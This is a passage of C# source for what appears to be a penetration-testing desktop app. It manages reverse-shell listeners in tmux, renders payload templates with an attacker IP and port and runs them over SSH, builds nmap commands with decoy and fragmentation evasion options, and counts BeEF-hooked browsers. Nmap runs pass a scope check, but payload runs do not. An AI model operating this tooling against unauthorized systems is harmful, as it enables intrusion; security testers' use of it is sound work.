            // drop listeners that no longer exist on the host
            foreach (var gone in _listeners.Where(x => !seen.Contains(x.Name)).ToList()) _listeners.Remove(gone);
            LsnGrid.Items.Refresh();
        }
        catch (Exception ex) { LsnStatus.Text = "refresh failed: " + ex.Message; }
    }

    private async void LsnStop_Click(object sender, RoutedEventArgs e)
    {
        if (LsnGrid.SelectedItem is not ListenerRow row) { LsnStatus.Text = "Select a listener."; return; }
        if (LsnHost.SelectedItem is not string name || _cfg.FindHost(name) is not { } h) return;
        try { await ExecutorFactory.Build(h).RunAsync($"tmux kill-session -t {row.Name} 2>/dev/null"); }
        catch { }
        await RefreshListeners();
        LsnStatus.Text = $"stopped {row.Name}";
    }

    private void LsnAttach_Click(object sender, RoutedEventArgs e)
    {
        if (LsnGrid.SelectedItem is not ListenerRow row) { LsnStatus.Text = "Select a listener."; return; }
        try { Clipboard.SetText($"tmux attach -t {row.Name}"); LsnStatus.Text = $"copied: tmux attach -t {row.Name} (run it in your terminal on the host)"; } catch { }
    }

    // ---------------- PAYLOADS tab ----------------

    private ListCollectionView? _plView;

    private void RefreshPayloadHosts()
    {
        var sshHosts = _cfg.SshHosts.Where(h => h.Kind == "ssh").ToList();
        PlDetectHost.Items.Clear();
        LsnHost.Items.Clear();
        foreach (var h in sshHosts) { PlDetectHost.Items.Add(h.Name); LsnHost.Items.Add(h.Name); }
        if (PlDetectHost.Items.Count > 0) PlDetectHost.SelectedIndex = 0;
        if (LsnHost.Items.Count > 0) LsnHost.SelectedIndex = 0;
    }

    private void UpdateLhostBadge() =>
        LhostBadge.Text = "LHOST: " + (string.IsNullOrWhiteSpace(_cfg.AttackIp) ? "—" : _cfg.AttackIp);

    private bool FilterPayload(object o)
    {
        if (o is not Payload p) return false;
        var q = PlSearch.Text?.Trim().ToLowerInvariant();
        return string.IsNullOrEmpty(q) || (p.Name + " " + p.Category + " " + p.Template).ToLowerInvariant().Contains(q);
    }

    private void PlSearch_TextChanged(object sender, TextChangedEventArgs e) => _plView?.Refresh();

    private void PlList_SelectionChanged(object sender, SelectionChangedEventArgs e) => RenderPayload();

    private void RenderPayload()
    {
        if (PlList.SelectedItem is not Payload p) return;
        PlName.Text = p.Name;
        PlRender.Text = PayloadLibrary.Render(p.Template, PlLhost.Text, PlLport.Text, PlRhost.Text);
    }

    private void PlVarsChanged(object sender, RoutedEventArgs e)
    {
        _cfg.AttackIp = PlLhost.Text.Trim();
        _cfg.AttackLport = string.IsNullOrWhiteSpace(PlLport.Text) ? "4444" : PlLport.Text.Trim();
        try { _cfg.Save(); } catch { }
        UpdateLhostBadge();
        RenderPayload();
    }

    private async void PlDetect_Click(object sender, RoutedEventArgs e)
    {
        if (PlDetectHost.SelectedItem is not string name || _cfg.FindHost(name) is not { } h)
        { PlStatus.Text = "No SSH host to detect from."; return; }
        PlStatus.Text = $"detecting from {name}…";
        try
        {
            var exec = ExecutorFactory.Build(h);
            var cmd = "X=$(ip -4 -o addr show tun0 2>/dev/null | awk '{print $4}' | cut -d/ -f1); " +
                      "[ -z \"$X\" ] && X=$(ip -4 -o addr | awk '{print $4}' | cut -d/ -f1 | grep -v '^127' | head -1); echo $X";
            var r = await exec.RunAsync(cmd);
            var ip = r.StdOut.Trim().Split('\n').FirstOrDefault(l => l.Trim().Length > 0)?.Trim() ?? "";
            if (ip.Length == 0) { PlStatus.Text = "could not detect an IP."; return; }
            PlLhost.Text = ip; _cfg.AttackIp = ip; _cfg.Save();
            UpdateLhostBadge(); RenderPayload();
            PlStatus.Text = $"LHOST = {ip} (from {name})";
        }
        catch (Exception ex) { PlStatus.Text = "detect failed: " + ex.Message; }
    }

    private void PlCopy_Click(object sender, RoutedEventArgs e)
    {
        if (!string.IsNullOrEmpty(PlRender.Text)) { try { Clipboard.SetText(PlRender.Text); PlStatus.Text = "copied."; } catch { } }
    }

    private async void PlRun_Click(object sender, RoutedEventArgs e)
    {
        if (string.IsNullOrWhiteSpace(PlRender.Text)) return;
        if (PlDetectHost.SelectedItem is not string name || _cfg.FindHost(name) is not { } h)
        { PlStatus.Text = "Select an SSH host to run on."; return; }
        PlStatus.Text = $"running on {name}…";
        try
        {
            var exec = ExecutorFactory.Build(h);
            var r = await exec.RunAsync(PlRender.Text);
            PlRender.Text += $"\n\n--- output ({name}, exit {r.ExitCode}) ---\n{r.StdOut}{r.StdErr}";
            PlStatus.Text = "done.";
        }
        catch (Exception ex) { PlStatus.Text = "run failed: " + ex.Message; }
    }

    // ---------------- NMAP BUILDER ----------------

    private string BuildNmap()
    {
        var a = new List<string> { "nmap" };
        var scan = (NmapScan.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "";
        var scanFlag = scan.Split(' ')[0];
        if (scanFlag.StartsWith('-')) a.Add(scanFlag);
        if (NmapPn.IsChecked == true) a.Add("-Pn");
        if (NmapN.IsChecked == true) a.Add("-n");
        if (NmapFast.IsChecked == true) a.Add("-F");
        if (!string.IsNullOrWhiteSpace(NmapPorts.Text)) a.Add($"-p {NmapPorts.Text.Trim()}");
        if (!string.IsNullOrWhiteSpace(NmapTopPorts.Text)) a.Add($"--top-ports {NmapTopPorts.Text.Trim()}");
        if (NmapSV.IsChecked == true) a.Add("-sV");
        if (NmapO.IsChecked == true) a.Add("-O");
        if (NmapA.IsChecked == true) a.Add("-A");
        if (NmapSC.IsChecked == true) a.Add("-sC");

        var scripts = new List<string>();
        if (NmapNseVuln.IsChecked == true) scripts.Add("vuln");
        if (NmapNseSafe.IsChecked == true) scripts.Add("safe");
        if (NmapNseDiscovery.IsChecked == true) scripts.Add("discovery");
        if (NmapNseAuth.IsChecked == true) scripts.Add("auth");
        if (!string.IsNullOrWhiteSpace(NmapScripts.Text)) scripts.Add(NmapScripts.Text.Trim());
        if (scripts.Count > 0) a.Add("--script=" + string.Join(",", scripts));

        a.Add("-T" + ((NmapTiming.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "4"));
        if (!string.IsNullOrWhiteSpace(NmapMinRate.Text)) a.Add($"--min-rate {NmapMinRate.Text.Trim()}");
        var vb = (NmapVerbose.SelectedItem as ComboBoxItem)?.Content?.ToString() ?? "";
        if (vb.StartsWith('-')) a.Add(vb);
        if (NmapOpen.IsChecked == true) a.Add("--open");
        if (NmapReason.IsChecked == true) a.Add("--reason");
        if (NmapTraceroute.IsChecked == true) a.Add("--traceroute");
        if (NmapFragment.IsChecked == true) a.Add("-f");
        if (!string.IsNullOrWhiteSpace(NmapDecoys.Text)) a.Add($"-D {NmapDecoys.Text.Trim()}");
        if (!string.IsNullOrWhiteSpace(NmapSourcePort.Text)) a.Add($"--source-port {NmapSourcePort.Text.Trim()}");
        if (!string.IsNullOrWhiteSpace(NmapExtra.Text)) a.Add(NmapExtra.Text.Trim());
        a.Add(string.IsNullOrWhiteSpace(NmapTarget.Text) ? "<target>" : NmapTarget.Text.Trim());
        return string.Join(' ', a);
    }

    private void NmapBuild_Click(object sender, RoutedEventArgs e) => NmapCommand.Text = BuildNmap();
    private void NmapCopy_Click(object sender, RoutedEventArgs e)
    { if (string.IsNullOrWhiteSpace(NmapCommand.Text)) NmapCommand.Text = BuildNmap(); try { Clipboard.SetText(NmapCommand.Text); NmapStatus.Text = "copied."; } catch { } }

    private async void NmapRun_Click(object sender, RoutedEventArgs e)
    {
        var target = NmapTarget.Text.Trim();
        if (target.Length == 0) { NmapStatus.Text = "Enter a target."; return; }
        if (string.IsNullOrWhiteSpace(NmapCommand.Text) || NmapCommand.Text.Contains("<target>")) NmapCommand.Text = BuildNmap();

        var profile = _scopeRepo is null ? null : await _scopeRepo.GetActiveAsync();
        var decision = ScopeGuard.Check(target, profile);
        if (!decision.Allowed) { NmapOutput.Text = "BLOCKED by scope:\n" + decision.Reason; return; }

        var hostName = NmapHost.SelectedItem as string ?? ToolRunner.LocalName;
        NmapOutput.Text = $"running on {hostName}…\n";
        NmapStatus.Text = "running…";
        try
        {
            var exec = new ToolRunner(_cfg, _scopeRepo, _jobRepo).BuildExecutor(hostName);
            var r = await exec.RunAsync(NmapCommand.Text, null, new Progress<string>(l => Dispatcher.Invoke(() => { NmapOutput.AppendText(l + "\n"); NmapOutput.ScrollToEnd(); })), default);
            NmapStatus.Text = $"done (exit {r.ExitCode})";
        }
        catch (Exception ex) { NmapStatus.Text = "error: " + ex.Message; NmapOutput.AppendText("\n" + ex.Message); }
    }

    // ---------------- DASHBOARD ----------------

    private async void DashRefresh_Click(object sender, RoutedEventArgs e) => await LoadDashboardAsync();

    private async Task LoadDashboardAsync()
    {
        DashTiles.Children.Clear();
        int targets = 0;
        if (_targetRepo is not null) { try { targets = (await _targetRepo.ListAsync()).Count; } catch { } }
        var sev = new Dictionary<string, int>();
        if (_jobRepo is not null)
        {
            try { sev = await _jobRepo.GetSeverityCountsAsync(); } catch { }
            try { DashJobs.ItemsSource = await _jobRepo.ListRecentAsync(15); } catch { }
        }
        int Total() => sev.Values.Sum();

        AddTile("Targets", targets.ToString(), "#2c6fb3", "Targets");
        AddTile("Critical", sev.GetValueOrDefault("Critical", 0).ToString(), "#8e1b1b", "History");
        AddTile("High", sev.GetValueOrDefault("High", 0).ToString(), "#c0392b", "History");
        AddTile("Medium", sev.GetValueOrDefault("Medium", 0).ToString(), "#c67c1a", "History");
        AddTile("Low/Info", (sev.GetValueOrDefault("Low", 0) + sev.GetValueOrDefault("Info", 0)).ToString(), "#4a5568", "History");
        AddTile("Findings", Total().ToString(), "#1f6f43", "History");
        AddTile("Listeners", $"{_listeners.Count} ({_listeners.Count(l => l.Status.Contains("CONNECTED"))} up)", "#2a3750", "Listeners");
        AddTile("Hooked browsers", (_beef?.Sessions.Count ?? 0).ToString(), "#2a3750", "BeEF");
        AddTile("Wordlists", _wordlistNames.Count.ToString(), "#2a3750", "Wordlists");
        DashStatus.Text = "updated " + DateTime.Now.ToString("HH:mm:ss");
    }

    private void AddTile(string label, string value, string colorHex, string tabHeader)
    {
        var brush = (SolidColorBrush)new BrushConverter().ConvertFromString(colorHex)!;
        var panel = new StackPanel();
        panel.Children.Add(new TextBlock { Text = value, FontSize = 26, FontWeight = FontWeights.Bold, Foreground = Brushes.White });
        panel.Children.Add(new TextBlock { Text = label + "  →", FontSize = 12, Foreground = Brushes.White, Opacity = 0.85 });
        var border = new Border
        {
            Background = brush, CornerRadius = new CornerRadius(8), Padding = new Thickness(16, 12, 16, 12),
            Width = 150, Margin = new Thickness(0, 0, 10, 10), Cursor = System.Windows.Input.Cursors.Hand,
            ToolTip = "Open " + tabHeader, Child = panel
        };
        border.MouseLeftButtonUp += (_, _) => SelectTab(tabHeader);
        DashTiles.Children.Add(border);
    }

    private void SelectTab(string header)
    {
        foreach (TabItem it in MainTabs.Items)
            if ((it.Header?.ToString() ?? "") == header) { MainTabs.SelectedItem = it; return; }
    }

    private async void DashDeleteJob_Click(object sender, RoutedEventArgs e)
    {
        if (_jobRepo is null) return;
        var ids = DashJobs.SelectedItems.Cast<JobRow>().Select(j => j.Id).ToList();
        if (ids.Count == 0) { DashStatus.Text = "select job(s) to delete."; return; }
        if (MessageBox.Show($"Delete {ids.Count} job(s) and their findings?", "Confirm",
            MessageBoxButton.YesNo, MessageBoxImage.Warning) != MessageBoxResult.Yes) return;
        foreach (var id in ids) { try { await _jobRepo.DeleteAsync(id); } catch (Exception ex) { AppendOutput("[jobs] " + ex.Message); } }
        await LoadDashboardAsync();
        await LoadHistoryAsync();
    }

    private void HelpButton_Click(object sender, RoutedEventArgs e)
    {
        var currentTab = (MainTabs.SelectedItem as TabItem)?.Header?.ToString();
        new HelpWindow(currentTab) { Owner = this }.Show();
    }

    // ---------------- helpers ----------------

    private static string FindRepoRoot()
    {
        var dir = new DirectoryInfo(AppContext.BaseDirectory);
        while (dir != null)
        {
            if (Directory.Exists(Path.Combine(dir.FullName, "plugins")) &&
                Directory.Exists(Path.Combine(dir.FullName, "docs")))
                return dir.FullName;
            dir = dir.Parent;
        }
        return Directory.GetCurrentDirectory();
    }
}
